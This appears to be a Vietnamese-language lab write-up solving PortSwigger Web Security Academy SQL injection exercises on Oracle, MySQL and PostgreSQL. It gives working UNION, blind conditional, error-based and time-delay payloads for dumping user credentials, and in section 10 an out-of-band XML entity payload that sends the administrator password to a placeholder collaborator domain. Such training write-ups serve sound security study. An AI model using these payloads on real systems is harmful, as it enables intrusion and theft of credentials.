# A. SQL Injection

---

## 1. Querying Database Type and Version on Oracle

* **Lab URL:** [https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle)

1. Kiểm tra số cột trả về bằng `ORDER BY` (tìm được **2 cột**), sau đó kiểm tra kiểu dữ liệu từng cột (cả 2 cột đều nhận kiểu chuỗi):
   ```sql
   ' UNION SELECT 1, NULL FROM dual-- -
   ```
2. Truy vấn thông tin phiên bản từ `V$VERSION`:
   ```sql
   ' UNION SELECT banner, 'a' FROM V$VERSION-- -
   ```
   URL encode ví dụ:
   ```text
   https://0af300b90472349680e60d6700a00016.web-security-academy.net/filter?category=Lifestyle%27%20union%20SELECT%20banner,%27a%27%20from%20V$VERSION--%20-
   ```

![image1](./images/image1.png)

---

## 2. Querying Database Type and Version on MySQL and Microsoft

* **Lab URL:** [https://0ae40087043e30d781412027009600e1.web-security-academy.net](https://0ae40087043e30d781412027009600e1.web-security-academy.net)

Thực hiện tương tự để xác định số cột và kiểu dữ liệu, sau đó lấy phiên bản:
```sql
' UNION SELECT VERSION(), 'a'-- -
```

URL encode ví dụ:
```text
https://0ae40087043e30d781412027009600e1.web-security-academy.net/filter?category=Lifestyle%27%20union%20select%20VERSION(),%27a%27--%20-
```

![image2](./images/image2.png)

![image3](./images/image3.png)

---

## 3. Listing Database Contents on Non-Oracle Databases

* **Lab URL:** [https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)

1. Nhận diện DBMS (nối chuỗi kiểu MySQL hoạt động -> MySQL, dùng `information_schema.tables` và `information_schema.columns`):
   ```sql
   /filter?category=Pets' UNION SELECT table_name, 'a' FROM information_schema.tables-- -
   ```
2. Sau khi xác định bảng `users_pdxmnn` và các cột `username_qaqijn`, `password_tvwnth`, trích xuất dữ liệu:
   ```sql
   /filter?category=Pets' UNION SELECT username_qaqijn, password_tvwnth FROM users_pdxmnn-- -
   ```
   Hoặc gộp chuỗi bằng `CONCAT`:
   ```sql
   /filter?category=Pets' UNION SELECT CONCAT(username_qaqijn, ',', password_tvwnth), 'a' FROM users_pdxmnn-- -
   ```

![image4](./images/image4.png)

![image5](./images/image5.png)

---

## 4. Listing Database Contents on Oracle

* **Lab URL:** [https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle)

Trên Oracle, sử dụng `ALL_TABLES` và `ALL_TAB_COLUMNS`:

1. Liệt kê tên bảng (tìm thấy `USERS_AFKMCP`):
   ```sql
   /filter?category=Accessories' UNION SELECT '1', table_name FROM ALL_TABLES-- -
   ```
2. Liệt kê tên cột của `USERS_AFKMCP` (`PASSWORD_OYOIXR`, `USERNAME_PKWKPG`, `EMAIL`):
   ```sql
   /filter?category=Accessories' UNION SELECT '1', column_name FROM ALL_TAB_COLUMNS WHERE table_name='USERS_AFKMCP'-- -
   ```
3. Lấy thông tin đăng nhập:
   ```sql
   /filter?category=Accessories' UNION SELECT USERNAME_PKWKPG, PASSWORD_OYOIXR FROM USERS_AFKMCP-- -
   ```

![image6](./images/image6.png)

![image7](./images/image7.png)

---

## 5. Retrieving Multiple Values in a Single Column (PostgreSQL)

* **Lab URL:** [https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column)

1. Xác định 2 cột, kiểm tra phép nối chuỗi `||` và truy vấn `information_schema.tables` -> xác nhận **PostgreSQL**.
2. Kiểm tra cột hiển thị dữ liệu (cột thứ 2) và liệt kê bảng:
   ```sql
   /filter?category=Accessories' UNION SELECT NULL, table_name FROM information_schema.tables-- -
   ```
3. Nối chuỗi `username` và `password` từ bảng `users` vào cột thứ 2:
   ```sql
   /filter?category=Accessories' UNION SELECT NULL, username || ',' || password FROM users-- -
   ```

![image8](./images/image8.png)

![image9](./images/image9.png)

---

## 6. Blind SQL Injection with Conditional Responses

* **Lab URL:** [https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses)

1. Lỗ hổng nằm ở cookie `TrackingId`: điều kiện đúng trả về `Welcome back!`, sai hoặc lỗi cú pháp thì không có `Welcome back!`.
2. Xác định số cột là 1 và DBMS là **PostgreSQL** (thông qua `information_schema.tables` và toán tử nối chuỗi `||`).
3. Kiểm tra điều kiện từng ký tự mật khẩu của `administrator`:
   ```sql
   Cookie: TrackingId=... ' AND (SELECT SUBSTRING(password FROM 1 FOR 1) FROM users WHERE username='administrator') = 'a'-- -
   ```
4. Dùng Burp Intruder để dò từng vị trí ký tự dựa trên sự xuất hiện của `Welcome back!`.

![image10](./images/image10.png)

![image11](./images/image11.png)

![image12](./images/image12.png)

![image13](./images/image13.png)

![image14](./images/image14.png)

![image15](./images/image15.png)

![image16](./images/image16.png)

![image17](./images/image17.png)

---

## 7. Blind SQL Injection with Conditional Errors

* **Lab URL:** [https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors)

1. Phân biệt trạng thái qua HTTP status code (ví dụ `500` khi gây lỗi có điều kiện và `200` khi không lỗi) trên **Oracle** (`dual`, nối chuỗi `||`, không hỗ trợ stacked queries).
2. Mẫu điều kiện gây lỗi khi biểu thức đúng:
   ```sql
   Cookie: TrackingId=... ' || (SELECT CASE WHEN ((SELECT SUBSTR(password, 1, 1) FROM users WHERE username='administrator') = 'a') THEN TO_CHAR(1/0) ELSE '' END FROM dual)-- -
   ```

![image18](./images/image18.png)

![image19](./images/image19.png)

![image20](./images/image20.png)

![image21](./images/image21.png)

![image22](./images/image22.png)

![image23](./images/image23.png)

![image24](./images/image24.png)

![image25](./images/image25.png)

![image26](./images/image26.png)

---

## 8. Visible Error-Based SQL Injection

* **Lab URL:** [https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based](https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based)

Trên **PostgreSQL**, khi ứng dụng hiển thị chi tiết lỗi hệ thống, có thể ép kiểu để lộ giá trị qua thông báo lỗi:
```sql
Cookie: TrackingId=a'|| CAST((SELECT password FROM users LIMIT 1) AS INT)-- -
```

![image27](./images/image27.png)

![image28](./images/image28.png)

![image29](./images/image29.png)

![image30](./images/image30.png)

![image31](./images/image31.png)

![image32](./images/image32.png)

---

## 9. Blind SQL Injection with Time Delays & Information Retrieval

* **Lab URLs:**
  * [https://portswigger.net/web-security/sql-injection/blind/lab-time-delays](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays)
  * [https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)

1. Khi phản hồi không đổi theo nội dung hay mã lỗi, dùng độ trễ thời gian (ví dụ `pg_sleep(...)` trên PostgreSQL) để suy luận đúng/sai.
2. Khi chạy Burp Intruder với time-based SQLi, đặt **Max concurrent requests = 1** trong Resource Pool để tránh nhiễu thời gian phản hồi giữa các request, và bật cột **Response received** để theo dõi độ trễ (ms).

![image33](./images/image33.png)

![image34](./images/image34.png)

![image35](./images/image35.png)

![image36](./images/image36.png)

---

## 10. Blind SQL Injection with Out-of-Band (OAST) & Data Exfiltration

* **Lab URLs:**
  * [https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band)
  * [https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration)

Khi truy vấn chạy bất đồng bộ và không phản hồi trực tiếp, dùng tương tác ngoài băng tần (DNS/HTTP tới domain collaborator) trên Oracle thông qua XML/external entity:

* **Kích hoạt tương tác OOB:**
  ```sql
  TrackingId=x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://<COLLABORATOR_DOMAIN>/"> %remote;]>'),'/l') FROM dual--
  ```
* **Trích xuất dữ liệu qua subdomain:**
  ```sql
  TrackingId=x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.<COLLABORATOR_DOMAIN>/"> %remote;]>'),'/l') FROM dual--
  ```

![image37](./images/image37.png)

![image38](./images/image38.png)

![image39](./images/image39.png)

![image40](./images/image40.png)

---

## 11. Bảng Tóm Tắt Nhanh

| Kỹ thuật / Lab | DBMS tiêu biểu | Cú pháp / Kỹ thuật cốt lõi |
| :--- | :--- | :--- |
| Version query | Oracle / MySQL | `V$VERSION` (`banner`), `VERSION()` |
| Liệt kê bảng & cột | MySQL, PostgreSQL, SQL Server / Oracle | `information_schema.tables`, `information_schema.columns` / `ALL_TABLES`, `ALL_TAB_COLUMNS` |
| Nối chuỗi | PostgreSQL, Oracle, SQLite / MySQL / SQL Server | `\|\|` / `CONCAT` / `'a''b'` / `'+'` |
| Conditional response | PostgreSQL | Dựa vào sự khác biệt nội dung phản hồi (`Welcome back!`) |
| Conditional error | Oracle | Dựa vào lỗi có điều kiện (ví dụ chia cho 0) làm đổi mã trạng thái |
| Visible error-based | PostgreSQL | Ép kiểu gây lỗi hiển thị giá trị truy vấn |
| Time-based blind | PostgreSQL | Hàm trễ như `pg_sleep(...)` với `Max concurrent requests = 1` |
| Out-of-band (OAST) | Oracle | Gửi yêu cầu ra domain ngoài kèm dữ liệu trích xuất |
